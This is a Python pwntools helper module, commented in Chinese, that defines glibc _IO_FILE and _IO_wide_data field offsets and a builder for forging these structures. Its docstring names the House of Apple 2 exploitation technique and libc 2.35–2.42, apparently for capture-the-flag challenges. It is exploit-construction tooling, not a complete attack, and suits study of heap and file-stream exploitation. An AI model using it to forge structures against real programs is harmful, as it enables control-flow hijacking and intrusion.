# -*- coding: utf-8 -*-
"""
House of Name / House of Apple 2 利用构造脚本。
- 设计目标版本: libc 2.35；与 IO_FILE_EXP_FIELDS.md 中链一致。
- 2.42 适配: _IO_FILE / _IO_wide_data 偏移（0xd8 vtable, 0x18/0x68, 0xa0 _wide_data, 0xe0 wide_vtable, 0x30 wide _IO_buf_base）
  在 glibc 2.35~2.42 间未发现官方布局变更，脚本可直接用于 2.42。若目标 libc 有 vtable 范围检查，
  需保证 vtable_addr 在合法表内或关闭检查（视题目而定）。
"""
from pwn import *
# ==================== 宏定义 ====================
# _IO_FILE flags 定义
_IO_MAGIC         = 0xFBAD0000
_IO_MAGIC_MASK    = 0xFFFF0000
_IO_USER_BUF      = 0x0001
_IO_UNBUFFERED    = 0x0002
_IO_NO_READS      = 0x0004
_IO_NO_WRITES     = 0x0008
_IO_EOF_SEEN      = 0x0010
_IO_ERR_SEEN      = 0x0020
_IO_DELETE_DONT_CLOSE = 0x0040
_IO_LINKED         = 0x0080
_IO_IN_BACKUP      = 0x0100
_IO_LINE_BUF       = 0x0200
_IO_TIED_PUT_GET   = 0x0400
_IO_CURRENTLY_PUTTING = 0x0800
_IO_IS_APPENDING   = 0x1000
_IO_IS_FILEBUF     = 0x2000
_IO_USER_LOCK      = 0x8000

# _IO_FILE flags2 定义
_IO_FLAGS2_MMAP = 1
_IO_FLAGS2_NOTCANCEL = 2
_IO_FLAGS2_USER_WBUF = 8
_IO_FLAGS2_NOCLOSE = 32
_IO_FLAGS2_CLOEXEC = 64
_IO_FLAGS2_NEED_LOCK = 128

# vtable 函数偏移定义
VTABLE_OFFSET_OVERFLOW = 0x18      # _IO_OVERFLOW 在 vtable 中的偏移
VTABLE_OFFSET_WDOALLOCATE = 0x68   # _IO_WDOALLOCATE 在 wide_vtable 中的偏移

# ==================== 表驱动设计 ====================

class FieldDefinition:
    """字段定义类"""
    def __init__(self, offset, size, packer, unpacker, default_value=0, description=""):
        self.offset = offset
        self.size = size
        self.packer = packer
        self.unpacker = unpacker
        self.default_value = default_value
        self.description = description



# _IO_FILE 字段定义表
IO_FILE_FIELDS = {
    '_flags': FieldDefinition(0x0, 4, p32, u32, 0xfbad208b, "文件标志"),
    '_IO_read_ptr': FieldDefinition(0x8, 8, p64, u64, 0, "读指针"),
    '_IO_read_end': FieldDefinition(0x10, 8, p64, u64, 0, "读结束指针"),
    '_IO_read_base': FieldDefinition(0x18, 8, p64, u64, 0, "读基址"),
    '_IO_write_base': FieldDefinition(0x20, 8, p64, u64, 0, "写基址"),
    '_IO_write_ptr': FieldDefinition(0x28, 8, p64, u64, 0, "写指针"),
    '_IO_write_end': FieldDefinition(0x30, 8, p64, u64, 0, "写结束指针"),
    '_IO_buf_base': FieldDefinition(0x38, 8, p64, u64, 0, "缓冲区基址"),
    '_IO_buf_end': FieldDefinition(0x40, 8, p64, u64, 0, "缓冲区结束"),
    '_IO_save_base': FieldDefinition(0x48, 8, p64, u64, 0, "保存基址"),
    '_IO_backup_base': FieldDefinition(0x50, 8, p64, u64, 0, "备份基址"),
    '_IO_save_end': FieldDefinition(0x58, 8, p64, u64, 0, "保存结束"),
    '_markers': FieldDefinition(0x60, 8, p64, u64, 0, "标记"),
    '_chain': FieldDefinition(0x68, 8, p64, u64, 0, "链指针"),
    '_fileno': FieldDefinition(0x70, 4, p32, u32, 0, "文件描述符"),
    '_flags2': FieldDefinition(0x74, 4, p32, u32, 0, "标志2"),
    '_old_offset': FieldDefinition(0x78, 8, p64, u64, 0xffffffffffffffff, "旧偏移"),
    '_cur_column': FieldDefinition(0x80, 2, p16, u16, 0, "当前列"),
    '_vtable_offset': FieldDefinition(0x82, 1, p8, u8, 0, "vtable偏移"),
    '_shortbuf': FieldDefinition(0x83, 1, lambda x: bytes(x)[:1] if isinstance(x, (bytes, bytearray)) else p8(x), lambda x: x[0] if x else 0, b'\x00', "短缓冲区"),
    '_lock': FieldDefinition(0x88, 8, p64, u64, 0, "锁"),
    '_offset': FieldDefinition(0x90, 8, p64, u64, 0xffffffffffffffff, "偏移"),
    '_codecvt': FieldDefinition(0x98, 8, p64, u64, 0, "编解码器"),
    '_wide_data': FieldDefinition(0xa0, 8, p64, u64, 0, "宽数据"),
    '_freeres_list': FieldDefinition(0xa8, 8, p64, u64, 0, "释放列表"),
    '_freeres_buf': FieldDefinition(0xb0, 8, p64, u64, 0, "释放缓冲区"),
    '_pad5': FieldDefinition(0xb8, 8, p64, u64, 0, "填充5"),
    '_mode': FieldDefinition(0xc0, 4, p32, u32, 0xffffffff, "模式"),
    '_unused2': FieldDefinition(0xc4, 20, lambda x: (bytes(x) + b'\x00' * 20)[:20], lambda x: x, b'\x00' * 20, "未使用2"),
    'vtable': FieldDefinition(0xd8, 8, p64, u64, 0, "虚函数表"),
}

LENGTH_IO_FILE_FIELDS = 0xe0
# 与 libc_gg_hjstck.gg2789_hjstck_file_field 共用时：关键字段偏移 0,8,0x20,0x28,0x30,0xa0,0xc0,0xd8 勿被 gg2789 覆盖；0x38 由 gg2789 用作 gg9 入口。

# _IO_wide_data 字段定义表
IO_WIDE_DATA_FIELDS = {
    '_IO_read_ptr': FieldDefinition(0x0, 8, p64, u64, 0, "宽读指针"),
    '_IO_read_end': FieldDefinition(0x8, 8, p64, u64, 0, "宽读结束指针"),
    '_IO_read_base': FieldDefinition(0x10, 8, p64, u64, 0, "宽读基址"),
    '_IO_write_base': FieldDefinition(0x18, 8, p64, u64, 0, "宽写基址"),
    '_IO_write_ptr': FieldDefinition(0x20, 8, p64, u64, 0, "宽写指针"),
    '_IO_write_end': FieldDefinition(0x28, 8, p64, u64, 0, "宽写结束指针"),
    '_IO_buf_base': FieldDefinition(0x30, 8, p64, u64, 0, "宽缓冲区基址"),
    '_IO_buf_end': FieldDefinition(0x38, 8, p64, u64, 0, "宽缓冲区结束"),
    '_IO_save_base': FieldDefinition(0x40, 8, p64, u64, 0, "宽保存基址"),
    '_IO_backup_base': FieldDefinition(0x48, 8, p64, u64, 0, "宽备份基址"),
    '_IO_save_end': FieldDefinition(0x50, 8, p64, u64, 0, "宽保存结束"),
    '_IO_state': FieldDefinition(0x58, 8, p64, u64, 0, "宽状态"),
    '_IO_last_state': FieldDefinition(0x68, 8, p64, u64, 0, "宽最后状态"),
    '_codecvt': FieldDefinition(0x78, 96, lambda x: (bytes(x) + b'\x00' * 96)[:96], lambda x: x, b'\x00' * 96, "宽编解码器"),
    '_shortbuf': FieldDefinition(0xd8, 4, p32, u32, 0, "宽短缓冲区"),
    'wide_vtable': FieldDefinition(0xe0, 8, p64, u64, 0, "宽虚函数表"),
}

LENGTH_IO_WIDE_DATA_FIELDS = 0xe8

# ==================== 通用结构体构造器 ====================
#
# 设计说明（避免截断与 flat 重叠）：
# - 旧写法：set_field_by_offset 会把写入的字节按「与字段重叠」拆成多段，用每段去更新对应字段（如 0x80 处写 8 字节
#   会更新 _cur_column(2)+_vtable_offset(1)+_shortbuf(1)，只占 4 字节，高 4 字节丢失）；且只有「未更新任何字段」时才
#   记入 custom_offsets。pack() 用 flat(fields 的 offset→bytes, custom_offsets)，若后来改为「始终记入 custom」就会
#   出现同一段既来自字段(0x80 2B, 0x82 1B, 0x83 1B)又来自 custom(0x80 8B)，flat() 报 overlap。
# - 现写法：set_field_by_offset 只做「按偏移记原始字节」到 custom_offsets，不按字段拆解。pack() 用整块 buffer：先按
#   字段填满，再用 custom_offsets 按偏移覆盖，这样按偏移写的整段会完整写出，且不会与字段段在 flat 里重叠。

class StructBuilder:
    """通用结构体构造器"""
    
    def __init__(self, field_definitions):
        """
        初始化结构体构造器
        
        Args:
            field_definitions: 字段定义字典
        """
        self.field_definitions = field_definitions
        self.fields = {}
        self.custom_offsets = {}
    
        # 初始化默认值
        for field_name, field_def in field_definitions.items():
            self.fields[field_name] = field_def.default_value
    
    def set_field(self, field_name, value):
        """
        设置字段值
        
        Args:
            field_name: 字段名
            value: 要设置的值
        """
        if field_name in self.field_definitions:
            self.fields[field_name] = value
        else:
            raise ValueError(f"Unknown field: {field_name}")
        return self
    
    def set_field_by_offset(self, offset, value):
        """
        按偏移写入原始字节，不按字段拆解。
        语义：在 offset 处写入 value 的字节表示，pack 时原样输出，与字段定义无关。
        若与某字段重叠，pack() 中 custom 区会覆盖该字段段，避免“按字段大小截断”（如 0x80 处 8 字节被拆成 2+1+1 只写出低 4 字节）。
        """
        bytes_value = self._convert_to_bytes(value)
        start_offset = (offset // 8) * 8
        end_offset = ((offset + len(bytes_value) - 1) // 8) * 8 + 8
        if offset > start_offset:
            bytes_value = b'\x00' * (offset - start_offset) + bytes_value
        if len(bytes_value) < (end_offset - start_offset):
            bytes_value = bytes_value + b'\x00' * ((end_offset - start_offset) - len(bytes_value))
        self.custom_offsets[start_offset] = bytes_value
        return self
    
    def _find_field_by_offset(self, offset):
        """根据偏移找到对应的字段名"""
        for field_name, field_def in self.field_definitions.items():
            if field_def.offset == offset:
                return field_name
        return None
    
    def _unpack_bytes_to_value(self, data, field_name):
        """将 bytes 数据解包回原始值"""
        if field_name in self.field_definitions:
            field_def = self.field_definitions[field_name]
            try:
                # 只解包字段大小对应的数据
                field_data = data[:field_def.size]
                return field_def.unpacker(field_data)
            except:
                # 如果解包失败，返回默认值
                return field_def.default_value
        return data
    
    def _convert_to_bytes(self, value):
        """将值转换为字节"""
        if isinstance(value, int):
            if value <= 0xff:
                return p8(value)
            elif value <= 0xffff:
                return p16(value)
            elif value <= 0xffffffff:
                return p32(value)
            else:
                return p64(value)
        elif isinstance(value, (list, tuple)):
            return b''.join([self._convert_to_bytes(v) for v in value])
        else:
            return bytes(value)
    
    def _pack_length(self):
        """结构体输出长度：字段最大 end 与 custom 最大 end 的较大值。"""
        l1 = max(fd.offset + fd.size for fd in self.field_definitions.values())
        if not self.custom_offsets:
            return l1
        l2 = max(
            off + (len(d) if isinstance(d, (bytes, bytearray)) else len(bytes(d)))
            for off, d in self.custom_offsets.items()
        )
        return max(l1, l2)

    def pack(self):
        """
        先按字段填满整块 buffer，再用 custom_offsets 按偏移覆盖。
        这样「按偏移写入」的整段字节会完整写出，且与字段区不会在 flat() 中产生重叠。
        """
        length = self._pack_length()
        buf = bytearray(length)
        for field_name, value in self.fields.items():
            fd = self.field_definitions[field_name]
            buf[fd.offset : fd.offset + fd.size] = fd.packer(value)
        for off, data in self.custom_offsets.items():
            data = bytes(data) if not isinstance(data, (bytes, bytearray)) else data
            buf[off : off + len(data)] = data
        return bytes(buf)
    
    def get_field_value(self, field_name):
        """获取字段值"""
        if field_name in self.fields:
            return self.fields[field_name]
        return None
    
    def __str__(self):
        lines = ["Struct Fields:"]
        for field_name, value in self.fields.items():
            if isinstance(value, int):
                lines.append(f"  {field_name}: {hex(value)}")
            else:
                lines.append(f"  {field_name}: {value}")
        return '\n'.join(lines)

# ==================== IOFileBuilder ====================

class IOFileBuilder(StructBuilder):
    """_IO_FILE_plus 结构体构造器"""
    
    def __init__(self):
        super().__init__(IO_FILE_FIELDS)
    
    @staticmethod
    def get_field_offset(field_name):
        """获取字段偏移"""
        if field_name in IO_FILE_FIELDS:
            return IO_FILE_FIELDS[field_name].offset
        raise ValueError(f"Unknown field: {field_name}")
    
    @staticmethod
    def extract_field_value(field_name, data):
        """从数据中提取字段值"""
        if field_name in IO_FILE_FIELDS:
            field_def = IO_FILE_FIELDS[field_name]
            if field_def.offset in data:
                try:
                    return field_def.unpacker(data[field_def.offset])
                except:
                    return 0
        return 0

# ==================== IOWideDataBuilder ====================

class IOWideDataBuilder(StructBuilder):
    """_IO_wide_data 结构体构造器"""
    
    def __init__(self):
        super().__init__(IO_WIDE_DATA_FIELDS)
    
    @staticmethod
    def get_field_offset(field_name):
        """获取字段偏移"""
        if field_name in IO_WIDE_DATA_FIELDS:
            return IO_WIDE_DATA_FIELDS[field_name].offset
        raise ValueError(f"Unknown field: {field_name}")
    
    @staticmethod
    def extract_field_value(field_name, data):
        """从数据中提取字段值"""
        if field_name in IO_WIDE_DATA_FIELDS:
            field_def = IO_WIDE_DATA_FIELDS[field_name]
            if field_def.offset in data:
                try:
                    return field_def.unpacker(data[field_def.offset])
                except:
                    return 0
        return 0